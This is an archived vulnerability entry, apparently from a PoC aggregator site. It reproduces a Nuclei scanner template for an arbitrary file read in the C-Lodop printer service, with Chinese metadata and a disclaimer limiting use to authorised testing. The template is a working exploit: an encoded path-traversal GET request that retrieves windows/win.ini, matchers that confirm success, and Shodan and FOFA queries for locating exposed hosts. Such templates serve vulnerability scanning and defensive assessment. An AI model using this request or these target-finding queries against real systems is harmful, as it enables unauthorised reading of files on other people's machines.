---
title: 'clodop-printer-lfi: C-Lodop Printer - Arbitrary File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: C-Lodop Printer
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/clodop-printer-lfi.yaml
biupoc_url: https://poc.biu.life/ti/JhJW8sh2OV6E6vXoTKmcDjebNz1VwdLiNHNW5raaamVBD-LoUz7i90M7T2h5GCUN2h0IVuwBrPKW8Emn5kJSrFaaxW2ewLzWgI0
references:
- https://github.com/emadshanab/goby-poc/blob/main/C-Lodop-Arbitrary-File-Read-(CNVD-2019-43826).json
- https://s4e.io/tools/c-lodop-printer-arbitrary-file-read
- https://gitee.com/xqdd/nuclei-templates?skip_mobile=true
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/clodop-printer-lfi.yaml
---

# clodop-printer-lfi: C-Lodop Printer - Arbitrary File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/JhJW8sh2OV6E6vXoTKmcDjebNz1VwdLiNHNW5raaamVBD-LoUz7i90M7T2h5GCUN2h0IVuwBrPKW8Emn5kJSrFaaxW2ewLzWgI0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：C-Lodop Printer
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The C-Lodop printer has an arbitrary file reading vulnerability. By constructing a special URL, it can read any file in the system.

## PoC

```yaml
id: clodop-printer-lfi

info:
  name: C-Lodop Printer - Arbitrary File Read
  author: DhiyaneshDk
  severity: high
  description: |
    The C-Lodop printer has an arbitrary file reading vulnerability. By constructing a special URL, it can read any file in the system.
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/8e4f0be1f75a71cffe4b2c2c558ad1cd4d03d9a7/%E7%BD%91%E7%BB%9C%E8%AE%BE%E5%A4%87%E6%BC%8F%E6%B4%9E/C-Lodop%E6%89%93%E5%8D%B0%E6%9C%BA%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  classification:
    cwe-id: CWE-23
  metadata:
    verified: true
    max-request: 1
    shodan-query: title:"Welcome to C-Lodop"
    fofa-query: title="C-Lodop"
  tags: c-lodop,lfi,printer,iot,intrusive,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fwindows%2fwin.ini"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "bit app support"
          - "fonts"
          - "extensions"
        condition: and

      - type: word
        part: header
        words:
          - "application/octet-stream"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022029f1b9c3d50f730fa930f5249961acfc78cd0124de494e9bd453ccf8e60e9152022100a4357c1a89e80c3124a7bbae1b4fce7e5f0c96db22e459fd08aec5fbec56cae8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_clodop-printer-lfi-c-lodop-printer-arbitrary-file-read.yaml`](../../pocs/2025/2025_clodop-printer-lfi-c-lodop-printer-arbitrary-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/clodop-printer-lfi.yaml
- https://github.com/emadshanab/goby-poc/blob/main/C-Lodop-Arbitrary-File-Read-(CNVD-2019-43826).json
- https://s4e.io/tools/c-lodop-printer-arbitrary-file-read
- https://gitee.com/xqdd/nuclei-templates?skip_mobile=true
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/clodop-printer-lfi.yaml
